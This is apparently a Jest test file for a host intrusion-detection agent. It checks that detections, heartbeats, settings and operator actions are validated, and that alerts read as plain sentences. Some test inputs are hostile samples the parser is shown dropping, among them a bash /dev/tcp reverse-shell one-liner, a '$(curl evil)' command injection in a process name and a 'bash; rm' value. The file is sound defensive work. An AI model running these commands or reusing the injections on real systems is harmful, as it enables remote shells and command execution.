/**
 * @jest-environment node
 *
 * SHIELD: host agent — everything an agent sends is checked and bounded;
 * settings and person actions are validated; issues read as plain sentences.
 */
import {
	DEFAULT_HOST_SETTINGS,
	fill,
	isPublicAddress,
	orderIssues,
	parseDetection,
	parseHeartbeat,
	parseHostSettings,
	parsePersonAction,
	parseReport,
	raisesHostPower,
	sentenceParts,
} from "@/lib/platform/host-agent/model";
import * as en from "@/constants/messages/en";

const now = new Date("2026-11-20T12:00:00Z");

const detection = (over: Record<string, unknown> = {}) => ({
	id: "abc123",
	kind: "reverse_shell",
	severity: "critical",
	confidence: 0.95,
	at: "2026-11-20T11:59:00Z",
	process: { pid: 4242, start: 99, name: "bash", exe: "/bin/bash", parent: "nginx", parentPid: 10, uid: 33, container: "abcdef012345", podUid: "" },
	remote: "203.0.113.9",
	remotePort: 4444,
	evidence: ["outbound_from:bash", "parent:nginx"],
	action: { kind: "freeze", status: "applied", target: "bash", id: "auto-freeze-1" },
	...over,
});

describe("parseDetection", () => {
	it("keeps shaped metadata", () => {
		const d = parseDetection(detection(), now);
		expect(d).toMatchObject({ kind: "reverse_shell", confidence: 0.95, remote: "203.0.113.9", remotePort: 4444, evidence: ["outbound_from:bash", "parent:nginx"] });
		expect(d?.process?.name).toBe("bash");
		expect(d?.at.toISOString()).toBe("2026-11-20T11:59:00.000Z");
	});
	it("refuses unknown kinds, bad ids and confidences", () => {
		expect(parseDetection(detection({ kind: "rm_rf" }), now)).toBeNull();
		expect(parseDetection(detection({ id: "../../x" }), now)).toBeNull();
		expect(parseDetection(detection({ confidence: 2 }), now)).toBeNull();
	});
	it("drops anything that looks like a command line or a payload", () => {
		const d = parseDetection(detection({ evidence: ["args:bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "parent:nginx"], remote: "not an ip", file: "relative/path", process: { pid: 1, name: "bash\n$(curl evil)" } }), now);
		expect(d?.evidence).toEqual(["parent:nginx"]);
		expect(d?.remote).toBeNull();
		expect(d?.file).toBeNull();
		expect(d?.process?.name).toBe("");
	});
	it("does not trust a clock more than a day off", () => {
		expect(parseDetection(detection({ at: "2020-01-01T00:00:00Z" }), now)?.at).toEqual(now);
	});
});

describe("parseReport", () => {
	it("caps the batch and counts what it dropped", () => {
		expect(parseReport({ detections: Array.from({ length: 201 }, () => detection()) }, now)).toBeNull();
		const r = parseReport({ detections: [detection(), { kind: "x" }], actionResults: [{ id: "a1", status: "applied" }, { id: "../", status: "applied" }, { id: "a2", status: "weird" }] }, now);
		expect(r?.detections).toHaveLength(1);
		expect(r?.dropped).toBe(1);
		expect(r?.actionResults.map((x) => [x.id, x.status])).toEqual([
			["a1", "applied"],
			["a2", "failed"],
		]);
	});
	it("refuses a body that is not an object", () => {
		expect(parseReport([], now)).toBeNull();
		expect(parseReport(null, now)).toBeNull();
	});
});

describe("parseHeartbeat", () => {
	it("bounds every list and normalizes the coverage", () => {
		const hb = parseHeartbeat({
			version: "1.40.0",
			hostname: "web-1\u0000",
			coverage: { mode: "ebpf", exec: true, connect: true, files: true, fileProcess: true },
			listening: Array.from({ length: 300 }, (_, i) => ({ port: i + 1, process: "nginx" })),
			decoys: { files: 4, ports: [2222, 99999], skipped: { "6379": "in_use" } },
			firewall: "confirmed",
		});
		expect(hb?.hostname).toBe("web-1");
		expect(hb?.coverage.mode).toBe("ebpf");
		expect(hb?.listening).toHaveLength(200);
		expect(hb?.decoys.ports).toEqual([2222]);
		expect(hb?.decoys.skipped).toEqual([{ port: 6379, why: "in_use" }]);
		expect(parseHeartbeat({ coverage: { mode: "kernel-rootkit" }, firewall: "drop-everything" })).toMatchObject({ coverage: { mode: "none" }, firewall: "unavailable" });
	});
});

describe("settings", () => {
	it("validates each field and keeps what is not sent", () => {
		const r = parseHostSettings({ mode: "auto", threshold: 0.8, actions: ["block_ip", "freeze"], allowAddresses: ["203.0.113.0/24", " "] }, DEFAULT_HOST_SETTINGS);
		expect(r.ok && r.settings).toMatchObject({ mode: "auto", threshold: 0.8, actions: ["block_ip", "freeze"], allowAddresses: ["203.0.113.0/24"], ttlMinutes: 60 });
		expect(parseHostSettings({ threshold: 0.2 }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "threshold" });
		expect(parseHostSettings({ actions: ["format_disk"] }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "actions" });
		expect(parseHostSettings({ allowProcesses: ["bash; rm"] }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "allowProcesses" });
		expect(parseHostSettings({ decoyPorts: [70000] }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "decoyPorts" });
		expect(parseHostSettings("x", DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "body" });
	});
	it("knows which changes give automatic response more power", () => {
		const auto = { ...DEFAULT_HOST_SETTINGS, mode: "auto" as const, actions: ["freeze" as const] };
		expect(raisesHostPower(DEFAULT_HOST_SETTINGS, auto)).toBe(true);
		expect(raisesHostPower(auto, { ...auto, threshold: 0.7 })).toBe(true);
		expect(raisesHostPower(auto, { ...auto, actions: ["freeze", "kill"] })).toBe(true);
		expect(raisesHostPower(auto, { ...auto, mode: "monitor" })).toBe(false);
		expect(raisesHostPower(auto, { ...auto, threshold: 0.95 })).toBe(false);
		expect(raisesHostPower({ ...auto, allowAddresses: ["1.2.3.4"] }, auto)).toBe(true);
	});
});

describe("person actions", () => {
	it("needs the right target for each kind", () => {
		expect(parsePersonAction({ kind: "block_ip", address: "203.0.113.9" }).ok).toBe(true);
		expect(parsePersonAction({ kind: "block_ip", address: "evil.example" })).toEqual({ ok: false, field: "address" });
		expect(parsePersonAction({ kind: "kill", pid: 1 })).toEqual({ ok: false, field: "pid" });
		expect(parsePersonAction({ kind: "freeze", pid: 4242, start: 99, name: "bash" }).ok).toBe(true);
		expect(parsePersonAction({ kind: "quarantine_pod", podUid: "x" })).toEqual({ ok: false, field: "podUid" });
		expect(parsePersonAction({ kind: "reboot" })).toEqual({ ok: false, field: "kind" });
		expect(parsePersonAction({ kind: "freeze", pid: 4242, ttlMinutes: 99999 })).toEqual({ ok: false, field: "ttlMinutes" });
	});
	it("knows public addresses", () => {
		for (const a of ["10.1.2.3", "192.168.0.1", "172.20.0.1", "127.0.0.1", "169.254.169.254", "100.64.0.1", "::1", "fd00::1", "fe80::1"]) expect(isPublicAddress(a)).toBe(false);
		for (const a of ["203.0.113.9", "8.8.8.8", "2001:db8::1"]) expect(isPublicAddress(a)).toBe(true);
	});
});

describe("plain sentences", () => {
	it("has a message for every kind and fills it", () => {
		const kinds = ["shell_from_web", "reverse_shell", "crypto_miner", "metadata_credential_theft", "sensitive_file_read", "privilege_escalation", "container_escape", "unexpected_outbound", "ai_agent_enumeration", "decoy_file_touched", "decoy_port_touched", "upload_backdoor", "persistence", "dns_tunnel", "udp_reverse_shell"] as const;
		for (const kind of kinds) {
			const { key } = sentenceParts({ kind, process: null, remote: "203.0.113.9", remotePort: 4444, file: null, decoy: null, localPort: 2222, evidence: [], score: null });
			expect(typeof (en as unknown as Record<string, unknown>)[key]).toBe("string");
		}
		const { key, values } = sentenceParts({ kind: "shell_from_web", process: { pid: 1, start: 0, name: "sh", parent: "nginx", container: "", podUid: "" }, remote: null, remotePort: null, file: null, decoy: null, localPort: null, evidence: [], score: null });
		expect(fill((en as unknown as Record<string, string>)[key], values)).toMatch(/^nginx started sh\./);
	});
	it("says a DNS tunnel with its zone and bounded name, an out-of-band callback and a UDP shell on its own", () => {
		const base = { process: { pid: 1, start: 0, name: "python3", parent: "bash", container: "", podUid: "" }, remote: "127.0.0.53", remotePort: 53, file: null, decoy: null, localPort: null, score: null } as const;
		const t = sentenceParts({ ...base, kind: "dns_tunnel", evidence: ["rule:tunnel", "encoded_labels", "zone:evil-c2.com", "name:mzxw6ytb.t.evil-c2.com", "unique_names:40"] });
		expect(t.key).toBe("HA_SENTENCE_DNS_TUNNEL");
		expect(fill((en as unknown as Record<string, string>)[t.key], t.values)).toMatch(/^python3 asked 40 unique, encoded-looking names under evil-c2\.com .*mzxw6ytb\.t\.evil-c2\.com/);
		const o = sentenceParts({ ...base, kind: "dns_tunnel", evidence: ["rule:oob_callback", "zone:oast.fun", "name:abc.oast.fun"] });
		expect(o.key).toBe("HA_SENTENCE_DNS_TUNNEL_OOB_CALLBACK");
		const s = sentenceParts({ ...base, kind: "udp_reverse_shell", remote: "203.0.113.9", remotePort: 4444, evidence: ["stdio:udp_socket"] });
		expect(fill((en as unknown as Record<string, string>)[s.key], s.values)).toContain("output (to 203.0.113.9:4444):");
		expect(parseDetection({ id: "d1", kind: "dns_tunnel", confidence: 0.8, evidence: ["zone:evil-c2.com", "name:mzxw6ytb.t.evil-c2.com"] }, new Date())?.kind).toBe("dns_tunnel");
	});
	it("says each upload backdoor rule in its own sentence, with the folder and never the file name", () => {
		const base = { kind: "upload_backdoor" as const, remote: null, remotePort: null, decoy: null, localPort: null, score: null, file: "/var/www/html/uploads" };
		const proc = { pid: 9, start: 0, name: "php", parent: "nginx", container: "", podUid: "" };
		for (const [rule, re] of [
			["backdoor.write_executable", /^A \.php file was written into the web or upload folder \/var\/www\/html\/uploads\./],
			["backdoor.write_served", /folder \/var\/www\/html\/uploads is a program/],
			["backdoor.chmod", /^php made a file in the web or upload folder \/var\/www\/html\/uploads executable/],
			["backdoor.exec", /^nginx ran a file from the web or upload folder \/var\/www\/html\/uploads\./],
		] as const) {
			const { key, values } = sentenceParts({ ...base, process: proc, evidence: [`rule:${rule}`, "sink:host.upload", "ext:php", "path_hash:0a1b2c3d"] });
			expect(fill((en as unknown as Record<string, string>)[key], values)).toMatch(re);
		}
		// An unknown rule falls back to the kind's sentence.
		expect(sentenceParts({ ...base, process: null, evidence: ["rule:backdoor.other"] }).key).toBe("HA_SENTENCE_UPLOAD_BACKDOOR");
		// The agent's detection parses with its labels kept.
		const d = parseDetection(
			{ id: "a".repeat(24), kind: "upload_backdoor", confidence: 0.95, severity: "critical", file: "/var/www/html/uploads", category: "upload", evidence: ["rule:backdoor.exec", "sink:host.upload", "dir:upload", "path_hash:0a1b2c3d", "ext:php", "parent:nginx", "signature:php.eval_request"] },
			new Date()
		);
		expect(d?.kind).toBe("upload_backdoor");
		expect(d?.evidence).toEqual(["rule:backdoor.exec", "sink:host.upload", "dir:upload", "path_hash:0a1b2c3d", "ext:php", "parent:nginx", "signature:php.eval_request"]);
		expect(d?.file).toBe("/var/www/html/uploads");
	});
	it("orders open and severe first", () => {
		const out = orderIssues([
			{ status: "resolved", severity: "critical", at: "2026-11-20T12:00:00Z" },
			{ status: "open", severity: "low", at: "2026-11-20T12:00:00Z" },
			{ status: "open", severity: "critical", at: "2026-11-20T11:00:00Z" },
		] as const);
		expect(out.map((i) => `${i.status}:${i.severity}`)).toEqual(["open:critical", "open:low", "resolved:critical"]);
	});
});

describe("decoy upload folders", () => {
	it("are a boolean setting, off by default, sent only with honeypots on", async () => {
		const { DEFAULT_HOST_SETTINGS } = await import("@/lib/platform/host-agent/model");
		expect(DEFAULT_HOST_SETTINGS.decoyUploads).toBe(false);
		expect(parseHostSettings({ decoyUploads: "yes" }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "decoyUploads" });
		const on = parseHostSettings({ decoyUploads: true }, DEFAULT_HOST_SETTINGS);
		expect(on).toMatchObject({ ok: true, settings: { decoyUploads: true } });
		jest.resetModules();
		jest.doMock("@/lib/prisma", () => ({ __esModule: true, default: {} }));
		const { heartbeatReply } = await import("@/lib/platform/host-agent/store");
		const host = { decoyKey: "k", cluster: null, node: null, deviceId: "dev_1" } as never;
		expect(heartbeatReply(host, { ...DEFAULT_HOST_SETTINGS, decoyUploads: true }).settings.honeypots.uploadFolders).toBe(false);
		expect(heartbeatReply(host, { ...DEFAULT_HOST_SETTINGS, honeypots: true, decoyUploads: true }).settings.honeypots.uploadFolders).toBe(true);
	});

	it("report how many are planted, and only known reasons when none are", () => {
		expect(parseHeartbeat({ decoys: { files: 2, uploadFolders: 3 } })?.decoys).toMatchObject({ uploadFolders: 3, uploadsIssue: "" });
		expect(parseHeartbeat({ decoys: { uploadsIssue: "no_file_sensor" } })?.decoys.uploadsIssue).toBe("no_file_sensor");
		expect(parseHeartbeat({ decoys: { uploadsIssue: "<script>", uploadFolders: 1e9 } })?.decoys).toMatchObject({ uploadsIssue: "", uploadFolders: 0 });
	});
});

describe("strict credential reads", () => {
	it("is a boolean setting, off by default, sent to the agent", async () => {
		const { DEFAULT_HOST_SETTINGS } = await import("@/lib/platform/host-agent/model");
		expect(DEFAULT_HOST_SETTINGS.strictCredentialReads).toBe(false);
		expect(parseHostSettings({ strictCredentialReads: "yes" }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "strictCredentialReads" });
		expect(parseHostSettings({ strictCredentialReads: true }, DEFAULT_HOST_SETTINGS)).toMatchObject({ ok: true, settings: { strictCredentialReads: true } });
		jest.resetModules();
		jest.doMock("@/lib/prisma", () => ({ __esModule: true, default: {} }));
		const { heartbeatReply } = await import("@/lib/platform/host-agent/store");
		const host = { decoyKey: "k", cluster: null, node: null, deviceId: "dev_1" } as never;
		expect(heartbeatReply(host, DEFAULT_HOST_SETTINGS).settings.strictCredentialReads).toBe(false);
		expect(heartbeatReply(host, { ...DEFAULT_HOST_SETTINGS, strictCredentialReads: true }).settings.strictCredentialReads).toBe(true);
	});
});

describe("macOS file reads", () => {
	it("is auto by default, takes only auto, always or off, and is sent to the agent", async () => {
		const { DEFAULT_HOST_SETTINGS } = await import("@/lib/platform/host-agent/model");
		expect(DEFAULT_HOST_SETTINGS.macFileReads).toBe("auto");
		for (const bad of ["sometimes", true, 1, null]) expect(parseHostSettings({ macFileReads: bad }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "macFileReads" });
		expect(parseHostSettings({ macFileReads: "off" }, DEFAULT_HOST_SETTINGS)).toMatchObject({ ok: true, settings: { macFileReads: "off" } });
		jest.resetModules();
		jest.doMock("@/lib/prisma", () => ({ __esModule: true, default: {} }));
		const { heartbeatReply } = await import("@/lib/platform/host-agent/store");
		const host = { decoyKey: "k", cluster: null, node: null, deviceId: "dev_1" } as never;
		expect(heartbeatReply(host, DEFAULT_HOST_SETTINGS).settings.macFileReads).toBe("auto");
		expect(heartbeatReply(host, { ...DEFAULT_HOST_SETTINGS, macFileReads: "always" }).settings.macFileReads).toBe("always");
	});
});

describe("persistence watch", () => {
	it("is a boolean setting, on by default, sent to the agent", async () => {
		const { DEFAULT_HOST_SETTINGS } = await import("@/lib/platform/host-agent/model");
		expect(DEFAULT_HOST_SETTINGS.persistenceWatch).toBe(true);
		expect(parseHostSettings({ persistenceWatch: "no" }, DEFAULT_HOST_SETTINGS)).toEqual({ ok: false, field: "persistenceWatch" });
		const off = parseHostSettings({ persistenceWatch: false }, DEFAULT_HOST_SETTINGS);
		expect(off).toMatchObject({ ok: true, settings: { persistenceWatch: false } });
		jest.resetModules();
		jest.doMock("@/lib/prisma", () => ({ __esModule: true, default: {} }));
		const { heartbeatReply } = await import("@/lib/platform/host-agent/store");
		const host = { decoyKey: "k", cluster: null, node: null, deviceId: "dev_1" } as never;
		expect(heartbeatReply(host, DEFAULT_HOST_SETTINGS).settings.persistence).toEqual({ enabled: true });
		expect(heartbeatReply(host, { ...DEFAULT_HOST_SETTINGS, persistenceWatch: false }).settings.persistence).toEqual({ enabled: false });
	});

	it("parses the agent's detection with its labels and says it plainly", () => {
		const d = parseDetection(
			{ id: "b".repeat(24), kind: "persistence", confidence: 0.8, severity: "high", file: "/root/.ssh/authorized_keys", category: "ssh_authorized_keys", process: { pid: 401, name: "tee", parent: "bash", uid: 0 }, evidence: ["change:modify", "place:ssh_authorized_keys", "owner_uid:0", "mode:0600", "writer:tee"] },
			new Date()
		);
		expect(d?.kind).toBe("persistence");
		expect(d?.evidence).toEqual(["change:modify", "place:ssh_authorized_keys", "owner_uid:0", "mode:0600", "writer:tee"]);
		const base = { kind: "persistence" as const, remote: null, remotePort: null, decoy: null, localPort: null, score: null, file: "/etc/cron.d/job" };
		const said = sentenceParts({ ...base, process: null, evidence: ["change:create", "place:cron", "writer:unattributed"] });
		expect(fill((en as unknown as Record<string, string>)[said.key], said.values)).toMatch(/^\/etc\/cron\.d\/job was created by a process the agent could not name\./);
		const benign = sentenceParts({ ...base, process: null, evidence: ["change:modify", "likely_benign", "package_manager:dpkg"] });
		expect(benign.key).toBe("HA_SENTENCE_PERSISTENCE_BENIGN");
		expect(fill((en as unknown as Record<string, string>)[benign.key], benign.values)).toMatch(/^\/etc\/cron\.d\/job was changed while dpkg was installing packages/);
	});
});
